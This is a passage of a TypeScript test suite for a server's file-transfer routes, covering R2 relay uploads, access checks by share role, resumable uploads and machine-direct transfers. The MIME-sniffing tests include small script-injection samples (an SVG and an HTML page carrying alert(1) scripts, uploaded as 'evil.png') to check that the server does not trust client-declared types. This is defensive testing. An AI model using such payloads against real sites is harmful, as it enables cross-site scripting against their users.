import { R2_RELAY_ERROR, R2_RELAY_MSG, R2_RELAY_PHASE, R2_RELAY_LIMITS } from '../../shared/r2-relay.js';
import { mkdtemp, rm, writeFile } from 'node:fs/promises';
import { tmpdir } from 'node:os';
import path from 'node:path';
import { beforeEach, describe, expect, it, vi } from 'vitest';
import { Hono } from 'hono';
import { FS_GENERIC_ERROR_CODES } from '../../shared/fs-error-codes.js';
import { ACCEPT_ENCODING_HEADER, CONTENT_ENCODING_HEADER } from '../../shared/http-header-names.js';
import {
  FILE_TRANSFER_LIMITS,
  fileTransferUploadTimeoutMs,
  FILE_TRANSFER_DIRECTORY_CAPABILITY,
  FILE_TRANSFER_DIRECTORY_QUERY_CAPABILITY,
  FILE_TRANSFER_DOWNLOAD_STREAM_CAPABILITY,
  FILE_TRANSFER_PATH_HANDLE_CAPABILITY,
  FILE_TRANSFER_PATH_MAX_BYTES,
  FILE_TRANSFER_MSG,
  FILE_TRANSFER_SHARED_ACTOR_CAPABILITY,
  FILE_TRANSFER_UPLOAD_FETCH_CAPABILITY,
  FILE_TRANSFER_RELAY_HEADER,
  FILE_TRANSFER_HTTP_RELAY_ERROR,
  formatFileTransferRangeRequest,
} from '../../shared/transport/file-transfer.js';
import {
  createProjectFileHandle,
  handleFileDownload,
  handleFileUpload,
} from '../../src/daemon/file-transfer-handler.js';
import { DIRECT_FILE_TRANSFER_UPLOAD_RECOVERY_CAPABILITY } from '../../shared/direct-file-transfer.js';
import {
  MACHINE_DIRECT_FILE_TRANSFER_CAPABILITY,
  MACHINE_DIRECT_FILE_FETCH_CAPABILITY,
  MACHINE_DIRECT_FILE_TRANSFER_LIMITS,
  MACHINE_DIRECT_FILE_TRANSFER_MSG,
} from '../../shared/machine-direct-file-transfer.js';

const { sendFileTransferRequestMock, isDaemonConnectedMock, hasDaemonCapabilityMock, daemonConnectionGenerationMock, mockResolveServerMemberAccessOrShareDeny, mockResolveHttpShareAccess, mockResolveHttpShareAccessForCoveredSession, queryOneMock, executeMock } = vi.hoisted(() => ({
  sendFileTransferRequestMock: vi.fn(),
  isDaemonConnectedMock: vi.fn(),
  hasDaemonCapabilityMock: vi.fn(),
  daemonConnectionGenerationMock: vi.fn(),
  mockResolveServerMemberAccessOrShareDeny: vi.fn(),
  mockResolveHttpShareAccess: vi.fn(),
  mockResolveHttpShareAccessForCoveredSession: vi.fn(),
  queryOneMock: vi.fn(),
  executeMock: vi.fn(async () => ({ changes: 1 })),
}));

vi.mock('../src/security/authorization.js', () => ({
  requireAuth: () => async (c: { req: { header: (name: string) => string | undefined }; set: (key: string, value: string) => void }, next: () => Promise<void>) => {
    if (!c.req.header('Authorization')) {
      return new Response(JSON.stringify({ error: 'unauthorized' }), {
        status: 401,
        headers: { 'Content-Type': 'application/json' },
      });
    }
    c.set('userId', 'user-1');
    if (c.req.header('X-Server-Id')) {
      c.set('nodeRole', 'full');
      c.set('authServerId', c.req.header('X-Server-Id')!);
    }
    return next();
  },
  resolveAuthOutcomeFresh: async (c: { req: { header: (name: string) => string | undefined } }) => {
    if (!c.req.header('Authorization')) return { auth: null };
    return {
      auth: {
        userId: 'user-1',
        role: 'owner',
        ...(c.req.header('X-Server-Id') ? { nodeRole: 'full', serverId: c.req.header('X-Server-Id')! } : {}),
      },
    };
  },
  resolveServerRole: vi.fn().mockResolvedValue('owner'),
}));

vi.mock('../src/ws/bridge.js', () => ({
  WsBridge: {
    get: () => ({
      isDaemonConnected: isDaemonConnectedMock,
      sendFileTransferRequest: sendFileTransferRequestMock,
      hasDaemonCapability: hasDaemonCapabilityMock,
      daemonConnectionGeneration: daemonConnectionGenerationMock,
    }),
  },
}));

vi.mock('../src/routes/share-http-auth.js', () => ({
  resolveServerMemberAccessOrShareDeny: (...args: unknown[]) => mockResolveServerMemberAccessOrShareDeny(...args),
  resolveHttpShareAccess: (...args: unknown[]) => mockResolveHttpShareAccess(...args),
  resolveHttpShareAccessForCoveredSession: (...args: unknown[]) => mockResolveHttpShareAccessForCoveredSession(...args),
}));

vi.mock('../src/util/logger.js', () => ({
  default: { info: vi.fn(), warn: vi.fn(), error: vi.fn(), debug: vi.fn() },
}));

vi.mock('../src/security/crypto.js', () => ({
  randomHex: (bytes: number) => 'a'.repeat(bytes * 2),
}));

import { fileTransferRoutes } from '../src/routes/file-transfer.js';
import { invalidateMachineAdmissionCache } from '../src/share/machine-admission-cache.js';
import logger from '../src/util/logger.js';

let lastMockDb: unknown;
function makeApp(serverUrl = 'http://localhost', r2Enabled = false, extraEnv: Record<string, string | undefined> = {}): Hono {
  const app = new Hono();
  app.use('/*', async (c, next) => {
    const db = { queryOne: queryOneMock, execute: executeMock };
    lastMockDb = db;
    (c as never as { env: { DB: unknown; SERVER_URL: string } }).env = {
      // `execute` is the durable machine-action audit (recorded before any controlled-node file operation starts).
      DB: db,
      SERVER_URL: serverUrl,
      ...(r2Enabled ? { USE_R2_RELAY: 'true', R2_ACCOUNT_ID: 'a'.repeat(32), R2_BUCKET: 'staging-test',
        R2_ACCESS_KEY_ID: 'test-access', R2_SECRET_ACCESS_KEY: 'test-secret' } : {}),
      ...extraEnv,
    };
    return next();
  });
  app.route('/api/server', fileTransferRoutes);
  return app;
}

function mockSharedFileAccess(role: 'viewer' | 'participant'): void {
  mockResolveServerMemberAccessOrShareDeny.mockResolvedValue({
    ok: false,
    reason: 'share-direct-surface-denied',
  });
  mockResolveHttpShareAccessForCoveredSession.mockResolvedValue({
    membership: 'none',
    actor: {
      kind: 'share',
      effectiveActorRole: role,
      coverage: { target: { kind: 'main', serverId: 'srv-1', sessionName: 'deck_project_brain' } },
    },
  });
}

function stagedObjectHead(init: RequestInit | undefined, size: number, compressible = true): Response {
  const encoding = new Headers(init?.headers).get(ACCEPT_ENCODING_HEADER);
  // R2 can omit Content-Length when it negotiates compression for text objects.
  const headers: HeadersInit = compressible && encoding !== 'identity'
    ? { [CONTENT_ENCODING_HEADER]: 'gzip' }
    : { 'content-length': String(size) };
  return new Response(null, { headers });
}

describe('file-transfer upload route', () => {
  beforeEach(() => {
    sendFileTransferRequestMock.mockReset();
    isDaemonConnectedMock.mockReset();
    hasDaemonCapabilityMock.mockReset();
    daemonConnectionGenerationMock.mockReset().mockReturnValue(1);
    isDaemonConnectedMock.mockReturnValue(true);
    hasDaemonCapabilityMock.mockReturnValue(true);
    mockResolveServerMemberAccessOrShareDeny.mockResolvedValue({ ok: true, role: 'owner' });
    mockResolveHttpShareAccess.mockReset().mockResolvedValue({ membership: 'none', actor: { kind: 'none' } });
    mockResolveHttpShareAccessForCoveredSession.mockReset();
    queryOneMock.mockReset();
    executeMock.mockClear();
    queryOneMock.mockResolvedValue({ user_id: 'user-1', node_role: 'full', exec_enabled: true, revoked_at: null, access_role: 'owner', access_source: 'owner', exec_granted: false });
    sendFileTransferRequestMock.mockResolvedValue({
      type: 'file.upload_done',
      attachment: {
        id: 'aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa.txt',
        source: 'upload',
        daemonPath: '/tmp/upload.txt',
        downloadable: true,
      },
      sourceIdentity: { size: 10, mtimeMs: 1, device: 2, inode: 3 },
    });
  });

  it('keeps unconfigured/old daemons and controlled nodes on the existing route without any R2 operation', async () => {
    const fetch = vi.fn(); vi.stubGlobal('fetch', fetch);
    try {
      const request = { method: 'POST', headers: { Authorization: 'Bearer test' } };
      expect((await makeApp().request('/api/server/srv-1/r2-relay/uploads', request)).status).toBe(204);
      hasDaemonCapabilityMock.mockReturnValue(false);
      expect((await makeApp('http://localhost', true).request('/api/server/srv-1/r2-relay/uploads', request)).status).toBe(204);
      hasDaemonCapabilityMock.mockReturnValue(true);
      queryOneMock.mockResolvedValue({ node_role: 'controlled' });
      expect((await makeApp('http://localhost', true).request('/api/server/srv-1/r2-relay/uploads', request)).status).toBe(204);
      expect(fetch).not.toHaveBeenCalled(); expect(sendFileTransferRequestMock).not.toHaveBeenCalled();
    } finally { vi.unstubAllGlobals(); }
  });

  it('binds an R2 upload to user/server/session and daemon pulls a fresh signed GET after size check', async () => {
    const app = makeApp('http://localhost', true);
    const stage = await app.request('/api/server/srv-1/r2-relay/uploads?sessionName=deck_project_brain', {
      method: 'POST', headers: { Authorization: 'Bearer test' }, body: JSON.stringify({ filename: 'a.txt', size: 5 }),
    });
    expect(stage.status).toBe(200);
    const { id, url } = await stage.json() as { id: string; url: string };
    expect(new URL(url).hostname).toBe(`${'a'.repeat(32)}.r2.cloudflarestorage.com`);
    const fetch = vi.fn().mockResolvedValue(new Response(null, { headers: { 'content-length': '5' } }));
    vi.stubGlobal('fetch', fetch);
    try {
      const commit = (server: string, session: string) => app.request(`/api/server/${server}/r2-relay/uploads/${id}/commit?sessionName=${session}`, { method: 'POST', headers: { Authorization: 'Bearer test' } });
      expect((await commit('srv-2', 'deck_project_brain')).status).toBe(403);
      expect((await commit('srv-1', 'deck_other_brain')).status).toBe(403);
      expect(sendFileTransferRequestMock).not.toHaveBeenCalled();
      const response = await commit('srv-1', 'deck_project_brain');
      expect(response.status).toBe(200);
      expect((await response.json()).attachment.serverId).toBe('srv-1');
      expect(fetch).toHaveBeenCalledTimes(1); expect(fetch.mock.calls[0]![1].method).toBe('HEAD');
      expect(sendFileTransferRequestMock.mock.calls[0]![1]).toMatchObject({
        type: FILE_TRANSFER_MSG.UPLOAD_FETCH,
        size: 5,
        originalName: 'a.txt',
        sessionName: 'deck_project_brain',
      });
      const get = new URL(sendFileTransferRequestMock.mock.calls[0]![1].downloadUrl);
      expect(get.searchParams.get('X-Amz-Expires')).toBe('900');
      expect(get.pathname).toBe(new URL(url).pathname);
      expect(get.searchParams.get('X-Amz-Signature')).not.toBe(new URL(url).searchParams.get('X-Amz-Signature'));

      // Session-less R2 uploads remain compatible and omit sessionName.
      const sessionlessStage = await app.request('/api/server/srv-1/r2-relay/uploads', {
        method: 'POST', headers: { Authorization: 'Bearer test' }, body: JSON.stringify({ filename: 'b.txt', size: 5 }),
      });
      expect(sessionlessStage.status).toBe(200);
      const { id: sessionlessId } = await sessionlessStage.json() as { id: string };
      const sessionlessCommit = await app.request(`/api/server/srv-1/r2-relay/uploads/${sessionlessId}/commit`, {
        method: 'POST', headers: { Authorization: 'Bearer test' },
      });
      expect(sessionlessCommit.status).toBe(200);
      expect(sendFileTransferRequestMock.mock.calls[1]![1]).not.toHaveProperty('sessionName');
    } finally { vi.unstubAllGlobals(); }
  });

  it('uses authorizeSessionFileAccess sessionName for token-pinned R2 relay uploads even without query sessionName', async () => {
    mockResolveServerMemberAccessOrShareDeny.mockResolvedValue({ ok: false, reason: 'share-participant-pinned' });
    mockResolveHttpShareAccessForCoveredSession.mockResolvedValue({
      membership: 'none',
      actor: {
        kind: 'share',
        effectiveActorRole: 'participant',
        coverage: { target: { kind: 'session', serverId: 'srv-1', sessionName: 'deck_pinned_tab' } },
      },
    });
    const baseApp = makeApp('http://localhost', true);
    const app = new Hono();
    app.use('/*', async (c, next) => {
      c.set('tokenSessionName' as never, 'deck_pinned_tab' as never);
      return next();
    });
    app.route('/', baseApp);

    const stage = await app.request('/api/server/srv-1/r2-relay/uploads', {
      method: 'POST', headers: { Authorization: 'Bearer test' }, body: JSON.stringify({ filename: 'shared.txt', size: 5 }),
    });
    expect(stage.status).toBe(200);
    const { id } = await stage.json() as { id: string };
    vi.stubGlobal('fetch', vi.fn().mockResolvedValue(new Response(null, { headers: { 'content-length': '5' } })));
    try {
      const commit = await app.request(`/api/server/srv-1/r2-relay/uploads/${id}/commit`, {
        method: 'POST', headers: { Authorization: 'Bearer test' },
      });
      expect(commit.status).toBe(200);
      expect(sendFileTransferRequestMock.mock.calls[0]![1]).toMatchObject({
        type: FILE_TRANSFER_MSG.UPLOAD_FETCH,
        sessionName: 'deck_pinned_tab',
      });
    } finally { vi.unstubAllGlobals(); }
  });

  it.each([
    { filename: 'page.html', size: 456_300, compressible: true },
    { filename: 'notes.md', size: 456_300, compressible: true },
    { filename: 'image.png', size: 456_300, compressible: false },
    { filename: 'empty.bin', size: 0, compressible: false },
  ])('commits R2 upload $filename using identity HEAD and preserves name and size', async ({ filename, size, compressible }) => {
    const app = makeApp('http://localhost', true);
    const headers = { Authorization: 'Bearer test' };
    const staged = await app.request('/api/server/srv-1/r2-relay/uploads', {
      method: 'POST', headers, body: JSON.stringify({ filename, size }),
    });
    expect(staged.status).toBe(200);
    const { id } = await staged.json() as { id: string };
    const fetch = vi.fn(async (_url: string, init: RequestInit) => stagedObjectHead(init, size, compressible));
    vi.stubGlobal('fetch', fetch);
    try {
      const commit = await app.request(`/api/server/srv-1/r2-relay/uploads/${id}/commit`, { method: 'POST', headers });
      expect(commit.status).toBe(200);
      expect(fetch).toHaveBeenCalledTimes(1);
      expect(fetch.mock.calls[0]![1].method).toBe('HEAD');
      expect(new Headers(fetch.mock.calls[0]![1].headers).get(ACCEPT_ENCODING_HEADER)).toBe('identity');
      expect(sendFileTransferRequestMock).toHaveBeenCalledTimes(1);
      expect(sendFileTransferRequestMock.mock.calls[0]![1]).toMatchObject({
        type: FILE_TRANSFER_MSG.UPLOAD_FETCH,
        originalName: filename,
        size,
      });
    } finally { vi.unstubAllGlobals(); }
  });

  it.each([
    { size: 5, length: '6' },
    { size: 0, length: undefined },
    { size: 0, length: '' },
    { size: 0, length: '0x0' },
    { size: 0, length: '0e0' },
    { size: 0, length: '0, 0' },
    { size: 0, length: '9007199254740992' },
  ])('rejects invalid R2 HEAD length $length for $size bytes before daemon fetch', async ({ size, length }) => {
    const app = makeApp('http://localhost', true);
    const headers = { Authorization: 'Bearer test' };
    const staged = await app.request('/api/server/srv-1/r2-relay/uploads', {
      method: 'POST', headers, body: JSON.stringify({ filename: 'a.bin', size }),
    });
    expect(staged.status).toBe(200);
    const { id } = await staged.json() as { id: string };
    vi.stubGlobal('fetch', vi.fn().mockResolvedValue(new Response(null, {
      headers: length === undefined ? {} : { 'content-length': length },
    })));
    try {
      const commit = await app.request(`/api/server/srv-1/r2-relay/uploads/${id}/commit`, { method: 'POST', headers });
      expect(commit.status).toBe(400);
      await expect(commit.json()).resolves.toEqual({ error: R2_RELAY_ERROR.INVALID });
      expect(sendFileTransferRequestMock).not.toHaveBeenCalled();
    } finally { vi.unstubAllGlobals(); }
  });

  it('streams R2 preparation progress/ETA then a signed GET without proxying any file body', async () => {
    sendFileTransferRequestMock.mockImplementation(async (_id, command, _timeout, onProgress) => {
      expect(command.type).toBe(R2_RELAY_MSG.DOWNLOAD);
      expect(new URL(command.uploadUrl).searchParams.get('X-Amz-Expires')).toBe(String(R2_RELAY_LIMITS.URL_TTL_SECONDS));
      onProgress({ type: R2_RELAY_MSG.PROGRESS, phase: R2_RELAY_PHASE.PREPARING, loadedBytes: 5, totalBytes: 10, speedBps: 1, etaSeconds: 5 });
      return { type: R2_RELAY_MSG.DONE, filename: '世界.txt', size: 10 };
    });
    const fetch = vi.fn(); vi.stubGlobal('fetch', fetch);
    try {
      const response = await makeApp('http://localhost', true).request(`/api/server/srv-1/r2-relay/downloads/${'b'.repeat(32)}`, { method: 'POST', headers: { Authorization: 'Bearer test' } });
      const events = (await response.text()).trim().split('\n').map((line) => JSON.parse(line));
      expect(events[0]).toMatchObject({ phase: R2_RELAY_PHASE.PREPARING, etaSeconds: 5, loadedBytes: 5 });
      expect(events[1].phase).toBe(R2_RELAY_PHASE.READY);
      const r2Disposition = new URL(events[1].url).searchParams.get('response-content-disposition');
      expect(r2Disposition).toBe("attachment; filename=\"__.txt\"; filename*=UTF-8''%E4%B8%96%E7%95%8C.txt");
      expect(fetch).not.toHaveBeenCalled();
    } finally { vi.unstubAllGlobals(); }

    // Boundary: Chinese + backslash + quote in R2 presigned response-content-disposition keeps RFC 9110 quoted-string valid
    sendFileTransferRequestMock.mockImplementationOnce(async (_id, command) => ({
      type: R2_RELAY_MSG.DONE, filename: '世界\\".txt\\', size: 12, downloadId: command.downloadId,
    }));
    vi.stubGlobal('fetch', vi.fn());
    try {
      const response = await makeApp('http://localhost', true).request(`/api/server/srv-1/r2-relay/downloads/${'c'.repeat(32)}`, { method: 'POST', headers: { Authorization: 'Bearer test' } });
      const events = (await response.text()).trim().split('\n').map((line) => JSON.parse(line));
      const readyEvent = events.find((e) => e.phase === R2_RELAY_PHASE.READY);
      expect(readyEvent?.url).toBeTruthy();
      const r2Disposition = new URL(readyEvent.url).searchParams.get('response-content-disposition') ?? '';
      const parsed = /^attachment; filename="((?:[^"\\]|\\.)*)"; filename\*=UTF-8''([^;]+)$/.exec(r2Disposition);
      expect(parsed, r2Disposition).not.toBeNull();
      expect(parsed![1]).toBe('__\\\\\\".txt\\\\');
      expect(decodeURIComponent(parsed![2])).toBe('世界\\".txt\\');
    } finally { vi.unstubAllGlobals(); }
  });

  it('refuses R2 writes from a shared viewer before signing or contacting daemon', async () => {
    mockSharedFileAccess('viewer');
    const response = await makeApp('http://localhost', true).request('/api/server/srv-1/r2-relay/uploads?sessionName=deck_project_brain', { method: 'POST', headers: { Authorization: 'Bearer test' }, body: JSON.stringify({ filename: 'a.txt', size: 5 }) });
    expect(response.status).toBe(403); expect(sendFileTransferRequestMock).not.toHaveBeenCalled();
  });

  it('rejects R2 upload staging and commit with destinationDirectory returning 409 capability_unavailable', async () => {
    mockSharedFileAccess('participant');
    const app = makeApp('http://localhost', true);
    // Staging rejects destinationDirectory with 409
    const stage = await app.request('/api/server/srv-1/r2-relay/uploads?sessionName=deck_project_brain', {
      method: 'POST', headers: { Authorization: 'Bearer test' },
      body: JSON.stringify({ filename: 'a.txt', size: 10, destinationDirectory: '/home/ai/target' }),
    });
    expect(stage.status).toBe(409);
    expect(sendFileTransferRequestMock).not.toHaveBeenCalled();

    // Oversize uploads (> MAX_FILE_SIZE) are rejected with 400
    const oversize = await app.request('/api/server/srv-1/r2-relay/uploads?sessionName=deck_project_brain', {
      method: 'POST', headers: { Authorization: 'Bearer test' },
      body: JSON.stringify({ filename: 'huge.bin', size: FILE_TRANSFER_LIMITS.MAX_FILE_SIZE + 1 }),
    });
    expect(oversize.status).toBe(400);
  });

  it('uses canonical SERVER_URL for the controlled-node staged download callback', async () => {
    const form = new FormData();
    form.append('file', new File(['hello'], 'hello.txt', { type: 'text/plain' }));

    const response = await makeApp('https://im.codes').request('http://internal-pod:3000/api/server/srv-1/upload', {
      method: 'POST',
      headers: { Authorization: 'Bearer test' },
      body: form,
    });

    expect(response.status).toBe(200);
    const message = sendFileTransferRequestMock.mock.calls[0]?.[1] as { downloadUrl: string };
    expect(new URL(message.downloadUrl).origin).toBe('https://im.codes');
  });

  describe.each([true, false])('upload type detection (relay capability %s)', (relay) => {
    it.each([
      ['image/png', '<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>', 'image/svg+xml'],
      ['image/jpeg', '<!doctype html><script>alert(1)</script>', 'text/html'],
      ['image/png', '\u0000unknown binary', 'application/octet-stream'],
      ['text/html', Buffer.from('iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mNkYAAAAAYAAjCB0C8AAAAASUVORK5CYII=', 'base64'), 'image/png'],
    ] as const)('does not trust client MIME %s', async (claimed, bytes, detected) => {
      hasDaemonCapabilityMock.mockImplementation((capability: string) => capability !== FILE_TRANSFER_UPLOAD_FETCH_CAPABILITY || relay);
      const app = makeApp();
      sendFileTransferRequestMock.mockImplementationOnce(async (_id, message) => {
        expect(message.mime).toBe(detected);
        if (relay) {
          const url = new URL(message.downloadUrl);
          const staged = await app.request(url.pathname + url.search);
          expect(staged.headers.get('content-type')).toBe(detected);
          expect(staged.headers.get('x-content-type-options')).toBe('nosniff');
          expect(staged.headers.get('content-security-policy')).toMatch(/^sandbox;/);
          expect(staged.headers.get('content-disposition')).toMatch(detected === 'image/png' ? /^inline;/ : /^attachment;/);
          expect(Buffer.from(await staged.arrayBuffer())).toEqual(Buffer.from(bytes));
        } else {
          expect(Buffer.from(message.content, 'base64')).toEqual(Buffer.from(bytes));
        }
        return { type: FILE_TRANSFER_MSG.UPLOAD_DONE, attachment: { id: 'a'.repeat(32), source: 'upload', daemonPath: '/tmp/sniffed', downloadable: true } };
      });
      const form = new FormData();
      form.append('file', new File([bytes], 'client.png', { type: claimed }));
      expect((await app.request('/api/server/srv-1/upload', { method: 'POST', headers: { Authorization: 'Bearer test' }, body: form })).status).toBe(200);
      expect(sendFileTransferRequestMock.mock.calls[0]?.[1]).toMatchObject({ mime: detected });
    });
  });

  it('sniffs the assembled file on resumable completion and replay, not the final chunk or the client label', async () => {
    const bytes = '<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>';
    const app = makeApp();
    const clientUploadId = `resumable_${crypto.randomUUID().replaceAll('-', '')}`;
    const request = (chunk: string, offset: number) => {
      const form = new FormData();
      form.append('file', new File([chunk], 'evil.png', { type: 'image/png' }));
      for (const [key, value] of Object.entries({ clientUploadId, uploadOffset: String(offset), uploadTotalSize: String(bytes.length), uploadOriginalName: 'evil.png', uploadLastModified: '1234' })) form.append(key, value);
      return app.request('/api/server/srv-1/upload', { method: 'POST', headers: { Authorization: 'Bearer test' }, body: form });
    };
    expect((await request(bytes.slice(0, 4), 0)).status).toBe(200);
    expect(sendFileTransferRequestMock).not.toHaveBeenCalled();
    expect((await request(bytes.slice(4), 4)).status).toBe(200);
    expect((await request(bytes.slice(4), 4)).status).toBe(200);
    for (const call of sendFileTransferRequestMock.mock.calls) expect(call[1]).toMatchObject({ mime: 'image/svg+xml', size: bytes.length });
    expect(sendFileTransferRequestMock).toHaveBeenCalledTimes(2);
  });

  it('mints an explicit-path handle only for a FULL source and capable controlled target', async () => {
    queryOneMock.mockResolvedValue({ user_id: 'user-1', node_role: 'controlled', exec_enabled: true, revoked_at: null, access_role: 'owner', access_source: 'owner', exec_granted: false });
    sendFileTransferRequestMock.mockResolvedValueOnce({
      type: FILE_TRANSFER_MSG.PATH_HANDLE_DONE,
      requestId: 'a'.repeat(32),
      attachment: {
        id: 'b'.repeat(32),
        source: 'local',
        serverId: '',
        daemonPath: '/tmp/report.txt',
        createdAt: new Date().toISOString(),
        downloadable: true,
      },
      sourceIdentity: { size: 10, mtimeMs: 1, device: 2, inode: 3 },
    });

    const res = await makeApp().request('/api/server/controlled-1/machine-file-handle', {
      method: 'POST',
      headers: {
        Authorization: 'Bearer source-token',
        'X-Server-Id': 'full-1',
        'Content-Type': 'application/json',
      },
      body: JSON.stringify({ path: '/tmp/report.txt' }),
    });

    expect(res.status).toBe(200);
    await expect(res.json()).resolves.toMatchObject({
      ok: true,
      attachment: { serverId: 'controlled-1', daemonPath: '/tmp/report.txt' },
    });
    expect(hasDaemonCapabilityMock).toHaveBeenCalledWith(FILE_TRANSFER_PATH_HANDLE_CAPABILITY);
    expect(sendFileTransferRequestMock).toHaveBeenCalledWith(
      expect.any(String),
      expect.objectContaining({ type: FILE_TRANSFER_MSG.PATH_HANDLE, path: '/tmp/report.txt' }),
      FILE_TRANSFER_LIMITS.DOWNLOAD_TIMEOUT_MS,
      undefined,
      1,
    );
  });

  it('allows a participant grant but denies a viewer grant for controlled-node files', async () => {
    sendFileTransferRequestMock.mockResolvedValue({
      type: FILE_TRANSFER_MSG.PATH_HANDLE_DONE,
      requestId: 'a'.repeat(32),
      attachment: {
        id: 'b'.repeat(32),
        source: 'local',
        serverId: '',
        daemonPath: '/tmp/report.txt',
        createdAt: new Date().toISOString(),
        downloadable: true,
      },
      sourceIdentity: { size: 10, mtimeMs: 1, device: 2, inode: 3 },
    });
    const request = () => makeApp().request('/api/server/controlled-1/machine-file-handle', {
      method: 'POST',
      headers: {
        Authorization: 'Bearer source-token',
        'X-Server-Id': 'full-1',
        'Content-Type': 'application/json',
      },
      body: JSON.stringify({ path: '/tmp/report.txt' }),
    });

    queryOneMock.mockResolvedValue({
      user_id: 'machine-owner', node_role: 'controlled', exec_enabled: true,
      revoked_at: null, access_role: 'participant', access_source: 'share', exec_granted: true,
    });
    expect((await request()).status).toBe(200);

    sendFileTransferRequestMock.mockClear();
    queryOneMock.mockResolvedValue({
      user_id: 'machine-owner', node_role: 'controlled', exec_enabled: true,
      revoked_at: null, access_role: 'viewer', access_source: 'share', exec_granted: false,
    });
    const denied = await request();
    expect(denied.status).toBe(403);
    expect(await denied.json()).toEqual({ error: 'target_forbidden' });
    expect(sendFileTransferRequestMock).not.toHaveBeenCalled();
  });

  it('singlecasts bounded machine-direct control without receiving file bytes', async () => {
    queryOneMock.mockResolvedValue({ user_id: 'user-1', node_role: 'controlled', exec_enabled: true, revoked_at: null, access_role: 'owner', access_source: 'owner', exec_granted: false });
    const request = {
      type: MACHINE_DIRECT_FILE_TRANSFER_MSG.REQUEST,
      requestId: 'r'.repeat(32),
      clientUploadId: 'c'.repeat(32),
      capability: 'A'.repeat(43),
      candidates: [{ host: '192.168.2.145', port: 45678 }],
      originalName: 'report.txt',
      size: 5,
      expiresAt: Date.now() + 10_000,
    };
    sendFileTransferRequestMock.mockResolvedValueOnce({
      type: MACHINE_DIRECT_FILE_TRANSFER_MSG.DONE,
      requestId: request.requestId,
      attachment: {
        id: 'b'.repeat(32), source: 'upload', serverId: '', daemonPath: '/uploads/report.txt',
        originalName: 'report.txt', size: 5, createdAt: new Date().toISOString(), downloadable: true,
      },
    });
    const beforeDispatch = Date.now();
    const res = await makeApp().request('/api/server/controlled-1/machine-direct-upload', {
      method: 'POST',
      headers: { Authorization: 'Bearer source', 'X-Server-Id': 'full-1', 'Content-Type': 'application/json' },
      body: JSON.stringify(request),
    });
    expect(res.status).toBe(200);
    await expect(res.json()).resolves.toMatchObject({
      type: MACHINE_DIRECT_FILE_TRANSFER_MSG.DONE,
      attachment: { serverId: 'controlled-1', size: 5 },
    });
    expect(hasDaemonCapabilityMock).toHaveBeenCalledWith(MACHINE_DIRECT_FILE_TRANSFER_CAPABILITY);
    expect(sendFileTransferRequestMock).toHaveBeenCalledWith(
      request.requestId,
      expect.objectContaining({ ...request, expiresAt: expect.any(Number) }),
      MACHINE_DIRECT_FILE_TRANSFER_LIMITS.TRANSFER_TIMEOUT_MS,
      undefined,
      1,
    );
    const forwarded = sendFileTransferRequestMock.mock.calls[0]?.[1] as { expiresAt: number };
    expect(forwarded.expiresAt).toBeGreaterThanOrEqual(beforeDispatch + MACHINE_DIRECT_FILE_TRANSFER_LIMITS.AUTHORITY_TTL_MS);
    expect(forwarded.expiresAt).toBeLessThanOrEqual(Date.now() + MACHINE_DIRECT_FILE_TRANSFER_LIMITS.AUTHORITY_TTL_MS);
    expect(forwarded.expiresAt).not.toBe(request.expiresAt);
    expect(JSON.stringify(sendFileTransferRequestMock.mock.calls[0]?.[1])).not.toContain('content');
  });

  it('singlecasts reverse-direct fetch with Server-local authority and no file bytes', async () => {
    queryOneMock.mockResolvedValue({ user_id: 'user-1', node_role: 'controlled', exec_enabled: true, revoked_at: null, access_role: 'owner', access_source: 'owner', exec_granted: false });
    const request = {
      type: MACHINE_DIRECT_FILE_TRANSFER_MSG.FETCH_REQUEST,
      requestId: 'f'.repeat(32),
      capability: 'B'.repeat(43),
      candidates: [{ host: '10.20.30.211', port: 45679 }],
      sourcePath: '/tmp/large.bin',
      expiresAt: Date.now() - 30 * 86_400_000,
    };
    sendFileTransferRequestMock.mockResolvedValueOnce({
      type: MACHINE_DIRECT_FILE_TRANSFER_MSG.FETCH_DONE,
      requestId: request.requestId,
      size: 4_294_967_296,
    });
    const beforeDispatch = Date.now();
    const res = await makeApp().request('/api/server/controlled-1/machine-direct-fetch', {
      method: 'POST',
      headers: { Authorization: 'Bearer source', 'X-Server-Id': 'full-1', 'Content-Type': 'application/json' },
      body: JSON.stringify(request),
    });
    expect(res.status).toBe(200);
    await expect(res.json()).resolves.toEqual({
      type: MACHINE_DIRECT_FILE_TRANSFER_MSG.FETCH_DONE,
      requestId: request.requestId,
      size: 4_294_967_296,
    });
    expect(hasDaemonCapabilityMock).toHaveBeenCalledWith(MACHINE_DIRECT_FILE_FETCH_CAPABILITY);
    const forwarded = sendFileTransferRequestMock.mock.calls[0]?.[1] as Record<string, unknown>;
    expect(forwarded).toMatchObject({ ...request, expiresAt: expect.any(Number) });
    expect(forwarded.expiresAt).toBeGreaterThanOrEqual(beforeDispatch + MACHINE_DIRECT_FILE_TRANSFER_LIMITS.AUTHORITY_TTL_MS);
    expect(forwarded.expiresAt).toBeLessThanOrEqual(Date.now() + MACHINE_DIRECT_FILE_TRANSFER_LIMITS.AUTHORITY_TTL_MS);
    expect(JSON.stringify(forwarded)).not.toContain('content');
  });

  it('rejects a reverse-direct fetch when the capable daemon generation is replaced while reading the body', async () => {
    queryOneMock.mockResolvedValue({ user_id: 'user-1', node_role: 'controlled', exec_enabled: true, revoked_at: null, access_role: 'owner', access_source: 'owner', exec_granted: false });
    let activeGeneration = 7;
    daemonConnectionGenerationMock.mockImplementation(() => activeGeneration);
    sendFileTransferRequestMock.mockImplementation(async (
      _requestId: string,
      _message: Record<string, unknown>,
      _timeoutMs: number,
      _onProgress: unknown,
      expectedGeneration: number | undefined,
    ) => {
      if (expectedGeneration !== activeGeneration) throw new Error('daemon_generation_changed');
      return { type: MACHINE_DIRECT_FILE_TRANSFER_MSG.FETCH_DONE, requestId: 'f'.repeat(32), size: 1 };
    });

    let releaseBody!: () => void;
    const requestBody = new ReadableStream<Uint8Array>({
      start(controller) {
        releaseBody = () => {
          controller.enqueue(new TextEncoder().encode(JSON.stringify({
            type: MACHINE_DIRECT_FILE_TRANSFER_MSG.FETCH_REQUEST,
            requestId: 'f'.repeat(32),
            capability: 'B'.repeat(43),
            candidates: [{ host: '10.20.30.211', port: 45679 }],
            sourcePath: '/tmp/large.bin',
            expiresAt: Date.now(),
          })));
          controller.close();
        };
      },
    });
